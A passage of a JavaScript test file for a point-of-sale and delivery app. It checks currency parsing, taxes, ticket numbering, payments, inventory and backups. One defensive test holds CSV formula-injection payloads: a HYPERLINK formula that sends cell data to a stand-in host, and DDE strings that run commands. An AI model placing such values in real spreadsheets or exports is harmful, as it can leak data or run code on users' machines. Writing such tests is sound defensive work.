/* =====================================================================
   tests/test_logic.js — Business logic (pure Node, nothing to install)
   Usage: node tests/test_logic.js
   Loads js/02-util.js, js/00-seed-data.js and js/01-store.js in an
   isolated context (memory only, like the app).
   ===================================================================== */
"use strict";
var fs = require("fs"),
  path = require("path"),
  vm = require("vm");
var ROOT = path.join(__dirname, "..");

var ok = 0,
  bad = 0,
  queue = [];
function check(name, fn) {
  queue.push([name, fn]);
}
function igual(a, b, m) {
  if (JSON.stringify(a) !== JSON.stringify(b))
    throw new Error((m || "") + " expected " + JSON.stringify(b) + ", obtenido " + JSON.stringify(a));
}
function cierto(c, m) {
  if (!c) throw new Error(m || "false condition");
}
function lanza(fn, text) {
  try {
    fn();
  } catch (e) {
    if (text && e.message.indexOf(text) < 0) throw new Error("error distinto: " + e.message);
    return;
  }
  throw new Error("did not throw");
}

/** Creates a new "browser" with the scripts loaded. seedMod(seed) allows changing the seed. */
function newContext(seedMod) {
  var ctx = {
    console: console,
    setTimeout: setTimeout,
    clearTimeout: clearTimeout,
    Promise: Promise,
    Date: Date,
    Math: Math,
    JSON: JSON,
  };
  ctx.window = ctx;
  ctx.LP_SIN_ASISTENTE = true;
  vm.createContext(ctx);
  require("./helper_i18n").preparar(ctx);
  ["public/js/02-util.js", "tests/test-data/00-seed-data.js"].forEach(function (f) {
    vm.runInContext(fs.readFileSync(path.join(ROOT, f), "utf8"), ctx, { filename: f });
  });
  if (seedMod) seedMod(ctx.LP.semilla);
  vm.runInContext(fs.readFileSync(path.join(ROOT, "public/js/01-store.js"), "utf8"), ctx, {
    filename: "01-store.js",
  });
  return ctx.LP;
}
/** First variant with a price whose product has this name. */
function varDe(LP, name) {
  var p = LP.datos.productos().filter(function (x) {
    return x.nombre === name;
  })[0];
  var v = p.variantes.filter(function (x) {
    return !x.sinPrecio && x.precio > 0;
  })[0];
  return { p: p, v: v };
}
function line(LP, x, boxes, price) {
  return {
    productoId: x.p.id,
    varianteId: x.v.id,
    descripcion: LP.datos.descripcion(x.p, x.v),
    cajas: boxes,
    precio: price !== undefined ? price : x.v.precio,
    unidades: x.v.unidades,
    oz: x.v.oz,
    aplicaSodaTax: x.p.aplicaSodaTax,
  };
}

/* ---------------- Utilidades ---------------- */
check("dinero() formatea centavos en USD", function () {
  var LP = newContext(),
    U = LP.util;
  igual(U.dinero(123456), "$1,234.56");
  igual(U.dinero(5), "$0.05");
  igual(U.dinero(-100), "-$1.00");
  igual(U.dinero(123456789), "$1,234,567.89");
});
check("aCentavos() without floating point errors", function () {
  var U = newContext().util;
  igual(U.aCentavos("1.005"), 101);
  igual(U.aCentavos("$1,234.5"), 123450);
  igual(U.aCentavos("0.1"), 10);
  igual(U.aCentavos(".29"), 29);
  igual(U.aCentavos("16.19"), 1619);
  igual(U.aCentavos("abc"), null);
  // a decimal comma is a decimal, never dropped: "12,50" used to be $1,250.00
  igual(U.aCentavos("12,50"), 1250);
  igual(U.aCentavos("12,5"), 1250);
  igual(U.aCentavos("1.234,50"), 123450);
  igual(U.aCentavos("1,234"), 123400);
  igual(U.aCentavos("1,234,567.89"), 123456789);
  igual(U.aCentavos("12,3456"), null);
  igual(U.aCentavos(""), null);
  igual(U.aCentavos("-3.25"), -325);
  // 0.1 + 0.2 in cents comes out exact
  igual(U.aCentavos("0.1") + U.aCentavos("0.2"), 30);
});
check(
  "proximoDiaHabil(): Monday to Sunday by default (Matías, Nov 27 2026: each company turns off the days it does not deliver)",
  function () {
    var U = newContext().util;
    igual(U.proximoDiaHabil("2026-11-12"), "2026-11-13"); // jueves → viernes
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14"); // Friday → Saturday
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15"); // Saturday → Sunday (delivered by default too)
    igual(U.proximoDiaHabil("2026-11-15"), "2026-11-16"); // domingo → lunes
    igual(U.diaSemana("2026-11-16"), 1);
    igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  }
);
check("proximoDiaHabil(): configurable delivery days and safeguard", function () {
  var U = newContext().util;
  U.setDeliveryDays([1, 2, 3, 4, 5]); // solo lunes a viernes
  igual(U.proximoDiaHabil("2026-11-13"), "2026-11-16"); // viernes → lunes
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-16");
  cierto(!U.isDeliveryDay("2026-11-14"));
  cierto(U.isDeliveryDay("2026-11-13"));
  U.setDeliveryDays([7, 3, 3, "6", 9, 0]); // unordered, repeated and with garbage → [3,6,7]
  igual(JSON.stringify(U.diasReparto()), "[3,6,7]");
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15"); // Saturday → Sunday
  igual(U.proximoDiaHabil("2026-11-15"), "2026-11-18"); // Sunday → Wednesday
  igual(U.proximoDiaHabil("2026-11-12", [1]), "2026-11-16"); // explicit list: Monday only
  U.setDeliveryDays([]); // empty → Monday to Sunday (never hangs)
  igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14");
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
  U.setDeliveryDays(null);
  igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  igual(U.proximoDiaHabil("2026-11-14", []), "2026-11-15");
});
check("formatoTelefono() and accent-insensitive search", function () {
  var U = newContext().util;
  igual(U.formatoTelefono("(215) 555 0142"), "215-555-0142");
  igual(U.formatoTelefono("+1 555 010 0100"), "555-010-0100");
  cierto(U.coincide("Público en general", "publico GENERAL"));
  cierto(!U.coincide("Café del Sur", "pizza"));
});
check("CSV: write and read with commas, quotes and newlines", function () {
  var U = newContext().util;
  var rows = [
    ["Nombre", "Dirección"],
    ['Pizza "Sol", Inc', "100 Main St\nPiso 2"],
    ["Á", ""],
  ];
  var txt = U.escribirCSV(rows);
  igual(U.readCSV(txt), rows);
  igual(U.readCSV("a;b\n1;2"), [
    ["a", "b"],
    ["1", "2"],
  ]);
});

check("CSV: a cell starting with = + - @ is not run as a formula (security, Nov 23)", function () {
  var U = newContext().util;
  function cell(v) {
    return U.readCSV(U.escribirCSV([["x"], [v]]))[1][0];
  }
  igual(cell('=HYPERLINK("http://x.example/?"&A1,"clic")'), '\'=HYPERLINK("http://x.example/?"&A1,"clic")');
  igual(cell("+cmd|' /C calc'!A0"), "'+cmd|' /C calc'!A0");
  igual(cell("-2+3+cmd|' /C calc'!A0"), "'-2+3+cmd|' /C calc'!A0");
  igual(cell("@SUM(1+1)*cmd|' /C calc'!A0"), "'@SUM(1+1)*cmd|' /C calc'!A0");
  igual(cell("\t=1+1"), "'\t=1+1");
  // the normal stays the same: numbers, negatives, phones with +, text with = in the middle
  igual(cell("-5"), "-5");
  igual(cell("-12.50"), "-12.50");
  igual(cell("+1 555-010-0100"), "+1 555-010-0100");
  igual(cell("(215) 555-0142"), "(215) 555-0142");
  igual(cell("Pizza = rica"), "Pizza = rica");
  igual(cell("Café -Sol"), "Café -Sol");
  igual(cell(1234), "1234");
  igual(cell(-3), "-3");
  igual(U.escribirCSV([[null, "a"]]).replace("\ufeff", ""), ",a");
});

/* ---------------- Sale calculation ---------------- */
check("calcularVenta(): subtotal, % discount, tax and Soda Tax in cents", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var cfg = JSON.parse(JSON.stringify(D.config()));
    var v = {
      lineas: [
        { cajas: 3, precio: 1619, oz: 12, unidades: 24, aplicaSodaTax: true },
        { cajas: 2, precio: 2039, oz: null, unidades: null, aplicaSodaTax: false },
      ],
      otrosCargos: 500,
      descuentoModo: "%",
      descuentoValor: 10,
    };
    var t = D.calcularVenta(v, cfg);
    igual(t.subtotal, 3 * 1619 + 2 * 2039);
    igual(t.descuento, Math.round(8935 * 0.1));
    igual(t.iva, 0);
    igual(t.sodaTax, 0);
    igual(t.total, 8935 + 500 - 894);
    igual(t.cajas, 5);
    cfg.impuestos.ivaActivo = true;
    cfg.impuestos.sodaActivo = true;
    t = D.calcularVenta(v, cfg);
    igual(t.sodaTax, Math.round(12 * 24 * 3 * 1.5), "soda"); // 1296 = $12.96
    igual(t.iva, Math.round(((8935 + 500 - 894) * 8) / 100), "iva");
    igual(t.total, 8935 + 500 - 894 + t.iva + 1296);
    cierto(Number.isInteger(t.total), "total entero");
  });
});

check("config.diasReparto: Monday to Sunday by default, saved, and drives the dates", function () {
  var LP = newContext(),
    D = LP.datos,
    U = LP.util;
  return D.iniciar().then(function () {
    igual(JSON.stringify(D.config().diasReparto), "[1,2,3,4,5,6,7]", "new company / existing config without the field");
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14");
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
    var c = JSON.parse(JSON.stringify(D.config()));
    c.diasReparto = [1, 2, 3, 4, 5];
    D.guardarConfig(c);
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-16");
    c.diasReparto = []; // lista vacía: salvaguarda
    D.guardarConfig(c);
    igual(JSON.stringify(D.config().diasReparto), "[1,2,3,4,5,6,7]");
    c.diasReparto = [1, 7];
    c.diasPorZona = { Norte: [1, 7] };
    c.zonas = ["Norte"];
    D.guardarConfig(c);
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
    cierto(D.zoneLeavesThatDay("Norte", "2026-11-15"), "the zone goes out on Sunday");
    cierto(!D.zoneLeavesThatDay("Norte", "2026-11-14"), "and not on Saturday");
  });
});

/* ---------------- Numbering, inventory, payments ---------------- */
check("Venta: ticket 25370 → 25371, invoice, inventario y pago parcial", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola"),
      takis = varDe(LP, "Takis");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 50 }], "Proveedor Ejemplo, carrito #1");
    igual(coca.v.existencias, 50);
    // (design change) only warns negative if the variant already had inventory loaded: 1 case of Takis is loaded
    D.recibirMercancia([{ varianteId: takis.v.id, cajas: 1 }], "");
    var r1 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 10), line(LP, takis, 3)] },
      { metodo: "Efectivo", recibido: 10000 }
    );
    igual(r1.venta.ticket, 25370);
    igual(r1.venta.invoice, "INV-" + new Date().getFullYear() + "-25370");
    igual(coca.v.existencias, 40);
    igual(takis.v.existencias, -2);
    cierto(r1.avisos.length === 1 && /negativo/.test(r1.avisos[0]), "aviso de negativo");
    igual(r1.pago.monto, 10000);
    igual(r1.pago.recibo, "REC-01001");
    igual(D.saldoVenta(r1.venta), r1.venta.total - 10000);
    igual(D.paymentState(r1.venta), "Parcial");
    var r2 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1001", lineas: [line(LP, coca, 1)] },
      { metodo: "Crédito", recibido: 0 }
    );
    igual(r2.venta.ticket, 25371);
    igual(r2.pago, null);
    igual(D.paymentState(r2.venta), "Pendiente");
    igual(D.config().numeracion.proximoTicket, 25372);
  });
});
check("Overpaid cash: payment = total, stores received and change", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 1, 1619)] },
      { metodo: "Efectivo", recibido: 2000 }
    );
    igual(r.pago.monto, 1619);
    igual(r.pago.recibido, 2000);
    igual(r.pago.cambio, 381);
    igual(D.paymentState(r.venta), "Pagado");
  });
});
check("Quote: COT-0001, no ticket, no inventory or balance", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var r = D.registrarVenta({ tipo: "cotizacion", clienteId: "CL-1000", lineas: [line(LP, coca, 5)] }, null);
    igual(r.venta.ticket, null);
    igual(r.venta.cotizacion, "COT-0001");
    igual(coca.v.existencias, 0);
    igual(D.saldoCliente("CL-1000"), 0);
    igual(D.config().numeracion.proximoTicket, 25370);
    var v = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 5)], deCotizacionId: r.venta.id },
      { metodo: "Crédito" }
    );
    igual(v.venta.ticket, 25370);
    igual(D.venta(r.venta.id).convertidaA, v.venta.id);
  });
});
check("Void: returns inventory, the number is not reused", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 20 }], "");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 8)] },
      { metodo: "Crédito" }
    );
    igual(coca.v.existencias, 12);
    D.anularVenta(r.venta.id, "prueba");
    igual(coca.v.existencias, 20);
    igual(D.saldoVenta(D.venta(r.venta.id)), 0);
    igual(D.saldoCliente("CL-1000"), 0);
    var r2 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 1)] },
      { metodo: "Crédito" }
    );
    igual(r2.venta.ticket, 25371, "no reutiliza 25370");
    // Even if someone lowers the next ticket, it never repeats
    D.config().numeracion.proximoTicket = 100;
    var r3 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 1)] },
      { metodo: "Crédito" }
    );
    igual(r3.venta.ticket, 25372);
  });
});
check("Payments: applied to the oldest tickets first; more than what is owed is refused", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var a = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1002", lineas: [line(LP, coca, 1, 10000)] },
      { metodo: "Crédito" }
    ).venta;
    a.fecha = "2026-01-01T12:00:00.000Z";
    var b = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1002", lineas: [line(LP, coca, 1, 5000)] },
      { metodo: "Crédito" }
    ).venta;
    igual(D.saldoCliente("CL-1002"), 15000);
    var dist = D.distributePayment("CL-1002", 12000);
    igual(
      dist.aplicaciones.map(function (x) {
        return [x.ticket, x.monto];
      }),
      [
        [a.ticket, 10000],
        [b.ticket, 2000],
      ]
    );
    lanza(function () {
      D.registrarPago({ clienteId: "CL-1002", monto: 20000, metodo: "Cheque" });
    }, "mayor que lo que debe");
    var p = D.registrarPago({ clienteId: "CL-1002", monto: 12000, metodo: "Cheque", referencia: "1234" });
    igual(p.recibo, "REC-01001");
    var first = D.paymentBalances(p);
    igual([first.anterior, first.posterior], [15000, 3000]);
    igual([first.tickets[a.id], first.tickets[b.id]], [0, 3000]);
    igual(D.paymentState(a), "Pagado");
    igual(D.saldoVenta(b), 3000);
    var p2 = D.registrarPago({ clienteId: "CL-1002", monto: 3000, metodo: "Zelle" });
    igual(D.saldoCliente("CL-1002"), 0);
    D.anularPago(p2.id);
    igual(D.saldoCliente("CL-1002"), 3000);
    D.anularPago(p.id);
    igual(D.saldoCliente("CL-1002"), 15000);
  });
});
check("Payments: one payment never mixes sample and real tickets, and the split offers only one kind", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    cierto(D.cargarDemo());
    var sample = D.ventas().find(function (v) {
      return v.demo && D.saldoVenta(v) > 0 && !D.cliente(v.clienteId).demo;
    });
    var customer = sample.clienteId,
      owedSample = D.saldoVenta(sample);
    var real = D.registrarVenta(
      { tipo: "venta", clienteId: customer, lineas: [line(LP, varDe(LP, "Coca-Cola"), 1, 5000)] },
      { metodo: "Crédito" }
    ).venta;
    igual(
      D.distributePayment(customer, 5000 + owedSample).sobrante,
      owedSample,
      "nothing of a real payment lands on a sample ticket"
    );
    function ids(saleId) {
      return D.payableTogether(customer, saleId).map(function (v) {
        return v.id;
      });
    }
    igual(ids(), [real.id], "real tickets go first, though the sample one is older");
    igual(ids(real.id), [real.id]);
    igual(ids(sample.id), [sample.id], "from a sample ticket, sample ones only");
    lanza(function () {
      D.registrarPago({
        clienteId: customer,
        monto: 5000 + owedSample,
        metodo: "Efectivo",
        aplicaciones: [
          { ventaId: real.id, monto: 5000 },
          { ventaId: sample.id, monto: owedSample },
        ],
      });
    }, "tickets de prueba con tickets reales");
    var p = D.registrarPago({ clienteId: customer, monto: 5000, metodo: "Efectivo" });
    igual([!!p.demo, D.saldoVenta(real), D.saldoVenta(sample)], [false, 0, owedSample]);
    igual(ids(), [sample.id], "with no real ticket left, the sample one can be paid");
    igual(!!D.registrarPago({ clienteId: customer, monto: owedSample, metodo: "Efectivo" }).demo, true);
  });
});
check("Sale edit: keeps the number, corrects inventory", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 30 }], "");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 10)] },
      { metodo: "Crédito" }
    );
    cierto(D.canBeEdited(r.venta));
    var e = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 4)], editandoId: r.venta.id },
      { metodo: "Crédito" }
    );
    igual(e.venta.ticket, r.venta.ticket);
    igual(coca.v.existencias, 26);
    igual(D.ventas().length, 1);
    D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    cierto(!D.canBeEdited(D.venta(r.venta.id)), "with payments it can no longer be edited");
  });
});
check("Count adjustment sets the stock and stores the difference; shortages", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 10 }], "");
    var m = D.ajustarExistencia(coca.v.id, 7, "conteo");
    igual(m.cajas, -3);
    igual(coca.v.existencias, 7);
    coca.v.minimo = 12;
    cierto(
      D.faltantes().some(function (x) {
        return x.variante.id === coca.v.id && x.falta === 5;
      })
    );
    D.devolucion(coca.v.id, 2, "cliente");
    igual(coca.v.existencias, 9);
  });
});
check("Deliveries: suggested truck, stop order, zone that does not go out", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    cierto(!D.zoneLeavesThatDay("New Jersey", "2026-11-16"), "NJ no sale lunes");
    cierto(D.zoneLeavesThatDay("New Jersey", "2026-11-17"), "NJ sale martes");
    igual(D.nextZoneDelivery("New Jersey", "2026-11-12"), "2026-11-17");
    var f = "2026-11-16";
    var a = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 30)], entrega: { fecha: f, camionId: "CAM-1" } },
      { metodo: "Crédito" }
    ).venta;
    // another customer from the same zone (Norte) → same suggested truck
    igual(D.suggestTruck(f, "Norte"), "CAM-1");
    var b = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1001", lineas: [line(LP, coca, 20)], entrega: { fecha: f, camionId: "CAM-1" } },
      { metodo: "Crédito" }
    ).venta;
    igual(
      D.paradas(f, "CAM-1").map(function (v) {
        return v.id;
      }),
      [a.id, b.id]
    );
    D.moverParada(b.id, -1);
    igual(
      D.paradas(f, "CAM-1").map(function (v) {
        return v.id;
      }),
      [b.id, a.id]
    );
    igual(D.truckBoxes("CAM-1", f), 50);
    D.actualizarEntrega(a.id, { estado: "entregado", recibidoPor: "José" });
    cierto(!!D.venta(a.id).entrega.entregadoEn);
    cierto(!D.canBeEdited(D.venta(a.id)), "entregada no se edita");
    D.actualizarEntrega(b.id, { camionId: "CAM-2" });
    igual(D.truckBoxes("CAM-1", f), 30);
  });
});

/* ---------------- Respaldo ---------------- */
check("Export → import (replace and merge) keeps everything", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 3)] },
      { metodo: "Efectivo", recibido: 1000 }
    );
    var json = JSON.parse(JSON.stringify(D.exportAll()));
    var nVar = 0;
    json.datos.productos.forEach(function (p) {
      nVar += p.variantes.length;
    });
    var LP2 = newContext(),
      D2 = LP2.datos;
    return D2.iniciar().then(function () {
      D2.importarTodo(json, "reemplazar");
      igual(D2.ventas().length, 1);
      igual(D2.pagos().length, 1);
      igual(D2.saldoCliente("CL-1000"), D.saldoCliente("CL-1000"));
      var nVar2 = 0;
      D2.productos().forEach(function (p) {
        nVar2 += p.variantes.length;
      });
      igual(nVar2, nVar, "presentaciones");
      var r = D2.importarTodo(json, "combinar");
      igual(r.ventas, 0, "combinar no duplica");
      lanza(function () {
        D2.importarTodo({ hola: 1 }, "reemplazar");
      }, "no es un respaldo");
    });
  });
});
check(
  "Export does not include the sync bookkeeping (remoto / remota) and does not touch the live objects; import still accepts the file",
  function () {
    var LP = newContext(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var cli = D.clientes()[0],
        prod = D.productos()[0];
      cli.remoto = { nombre: "x", telefono: "1" };
      prod.remoto = { nombre: "y" };
      prod.variantes[0].remota = true;
      prod.variantes[0].remoto = { precio: 1 };
      D.movimientos().push({
        id: "m-remoto",
        tipo: "entrada",
        remoto: true,
        variante: prod.variantes[0].id,
        unidades: 1,
      });
      var text = JSON.stringify(D.exportAll());
      cierto(!/"remot[oa]"/.test(text), "neither remoto nor remota in the file");
      cierto(
        cli.remoto && prod.remoto && prod.variantes[0].remota && prod.variantes[0].remoto,
        "the live objects keep their own"
      );
      var json = JSON.parse(text);
      igual(json.datos.clientes.length, D.clientes().length);
      igual(json.datos.clientes[0].nombre, cli.nombre, "the rest of the fields stay the same");
      var LP2 = newContext(),
        D2 = LP2.datos;
      return D2.iniciar().then(function () {
        var r = D2.importarTodo(json, "reemplazar");
        igual(r.clientes, D.clientes().length);
        igual(D2.productos().length, D.productos().length);
      });
    });
  }
);
check("Demo: loading and deleting leaves stock and numbering as they were", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var before = JSON.stringify(D.productos());
    cierto(D.cargarDemo());
    cierto(D.ventas().length === 6 && D.pagos().length === 3, "6 ventas, 3 pagos");
    igual(D.config().numeracion.proximoTicket, 25370);
    D.deleteDemo();
    igual(D.ventas().length, 0);
    igual(JSON.stringify(D.productos()), before);
  });
});

/* ---------------- Merging a new seed ---------------- */
/* ---------------- Added by quality control ---------------- */
check("calcularVenta(): $ discount, other charges, Soda Tax only on flagged lines and with oz×units", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var cfg = JSON.parse(JSON.stringify(D.config()));
    cfg.impuestos.sodaActivo = true;
    cfg.impuestos.ivaActivo = false;
    var v = {
      lineas: [
        { cajas: 2, precio: 2995, oz: 20, unidades: 24, aplicaSodaTax: true }, // 20×24×2×1.5 = 1440
        { cajas: 4, precio: 899, oz: 16.9, unidades: 24, aplicaSodaTax: false }, // water: no Soda Tax
        { cajas: 1, precio: 1000, oz: null, unidades: null, aplicaSodaTax: true }, // no oz: can't be computed → 0
      ],
      otrosCargos: 250,
      descuentoModo: "$",
      descuentoValor: 1000,
    };
    var t = D.calcularVenta(v, cfg);
    igual(t.subtotal, 2 * 2995 + 4 * 899 + 1000);
    igual(t.descuento, 1000);
    igual(t.otrosCargos, 250);
    igual(t.sodaTax, 1440);
    igual(t.iva, 0);
    igual(t.total, t.subtotal + 250 - 1000 + 1440);
    igual(t.cajas, 7);
    cfg.impuestos.sodaActivo = false;
    igual(D.calcularVenta(v, cfg).sodaTax, 0, "apagado");
    cfg.impuestos.ivaActivo = true;
    igual(D.calcularVenta(v, cfg).iva, Math.round((t.subtotal + 250 - 1000) * 0.08), "IVA 8 % sobre base");
    // default config: sales tax and Soda Tax off
    igual(D.config().impuestos.ivaActivo, false);
    igual(D.config().impuestos.sodaActivo, false);
  });
});
check("Special price per customer: precioPara() and the sale uses it", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var c = D.cliente("CL-1003");
    c.preciosEspeciales = {};
    c.preciosEspeciales[coca.v.id] = 1500;
    D.guardarCliente(c);
    igual(D.precioPara("CL-1003", coca.v.id), { precio: 1500, especial: true });
    igual(D.precioPara("CL-1000", coca.v.id), { precio: coca.v.precio, especial: false });
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1003", lineas: [line(LP, coca, 2, D.precioPara("CL-1003", coca.v.id).precio)] },
      { metodo: "Crédito" }
    );
    igual(r.venta.total, 3000);
    igual(D.saldoCliente("CL-1003"), 3000);
  });
});
check("Numbering: receipts are consecutive and never go below the last used", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 5)] }, { metodo: "Crédito" });
    var p1 = D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    D.config().numeracion.proximoRecibo = 1;
    var p2 = D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    igual([p1.recibo, p2.recibo], ["REC-01001", "REC-01002"]);
    var tickets = [];
    for (var i = 0; i < 5; i++)
      tickets.push(
        D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 1)] }, { metodo: "Crédito" })
          .venta.ticket
      );
    igual(tickets, [25371, 25372, 25373, 25374, 25375], "correlativos sin saltos");
  });
});
check(
  "Payment states: Pending → Partial → Paid; voiding a payment goes back; a voided sale does not add to the balance",
  function () {
    var LP = newContext(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var coca = varDe(LP, "Coca-Cola");
      var v = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1004", lineas: [line(LP, coca, 1, 5000)] },
        { metodo: "Crédito" }
      ).venta;
      igual(D.paymentState(v), "Pendiente");
      var a = D.registrarPago({ clienteId: "CL-1004", monto: 2000, metodo: "Zelle" });
      igual(D.paymentState(v), "Parcial");
      igual(D.saldoVenta(v), 3000);
      var b = D.registrarPago({ clienteId: "CL-1004", monto: 3000, metodo: "Cheque", referencia: "77" });
      igual(D.paymentState(v), "Pagado");
      igual(D.saldoCliente("CL-1004"), 0);
      D.anularPago(b.id, "cheque rebotado");
      igual(D.paymentState(v), "Parcial");
      igual(D.saldoCliente("CL-1004"), 3000);
      cierto(D.pago(b.id).anulado === true, "the payment is marked voided, not deleted");
      D.anularPago(a.id);
      igual(D.paymentState(v), "Pendiente");
      var w = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1004", lineas: [line(LP, coca, 1, 7000)] },
        { metodo: "Crédito" }
      ).venta;
      D.anularVenta(w.id, "error");
      igual(D.saldoCliente("CL-1004"), 5000);
    });
  }
);
check("Inventario: entrada suma, venta resta, movimientos registrados con tipo", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia(
      [
        { varianteId: coca.v.id, cajas: 15 },
        { varianteId: coca.v.id, cajas: 5 },
      ],
      "Proveedor Ejemplo, carrito #9"
    );
    igual(coca.v.existencias, 20);
    D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, coca, 6)] }, { metodo: "Crédito" });
    igual(coca.v.existencias, 14);
    var types = D.movimientos()
      .filter(function (m) {
        return m.varianteId === coca.v.id;
      })
      .map(function (m) {
        return m.tipo + ":" + m.cajas;
      });
    igual(types, ["entrada:15", "entrada:5", "venta:-6"]);
  });
});

check(
  "Inventario sin cargar = neutro (no faltante); 'Controlar inventario' apagado no descuenta ni devuelve",
  function () {
    var LP = newContext(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var pepsi = varDe(LP, "Pepsi");
      igual(D.stockState(pepsi.v), "sincargar");
      var r = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, pepsi, 4)] },
        { metodo: "Crédito" }
      );
      igual(r.avisos.length, 0, "no notice if it was never loaded");
      igual(D.faltantes().length, 0, "no cuenta como faltante");
      D.recibirMercancia([{ varianteId: pepsi.v.id, cajas: 4 }], "");
      igual(D.stockState(pepsi.v), "agotado");
      igual(D.faltantes().length, 1);
      D.config().controlarInventario = false;
      var before = pepsi.v.existencias,
        moves = D.movimientos().length;
      var r2 = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1000", lineas: [line(LP, pepsi, 5)] },
        { metodo: "Crédito" }
      );
      igual(pepsi.v.existencias, before);
      igual(D.movimientos().length, moves);
      igual(r2.venta.inventarioDescontado, false);
      igual(D.stockState(pepsi.v), "apagado");
      igual(D.faltantes().length, 0);
      D.config().controlarInventario = true;
      D.anularVenta(r2.venta.id);
      igual(pepsi.v.existencias, before, "does not return what was not deducted");
      D.anularVenta(r.venta.id);
      igual(pepsi.v.existencias, before + 4, "does return what was deducted");
    });
  }
);
check(
  "Payment receipts: each one keeps the balance of its moment, also when the payments come from the server",
  function () {
    // tester, Dec 23: a $69 ticket paid with $60 and then $9; the first receipt said "Previous balance $60, Current balance $0"
    var LP = newContext(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var x = varDe(LP, "Coca-Cola");
      function sell(price, at) {
        var v = D.registrarVenta(
          { tipo: "venta", clienteId: "CL-1003", lineas: [line(LP, x, 1, price)] },
          { metodo: "Crédito" }
        ).venta;
        v.fecha = at;
        return v;
      }
      function pay(sales, at) {
        var p = D.registrarPago({
          clienteId: "CL-1003",
          monto: sales.reduce(function (s, y) {
            return s + y[1];
          }, 0),
          metodo: "Efectivo",
          aplicaciones: sales.map(function (y) {
            return { ventaId: y[0].id, ticket: y[0].ticket, monto: y[1] };
          }),
        });
        p.fecha = at;
        return p;
      }
      function balances(p) {
        var r = D.paymentBalances(p);
        return [r.anterior, r.posterior].concat(
          p.aplicaciones.map(function (a) {
            return r.tickets[a.ventaId];
          })
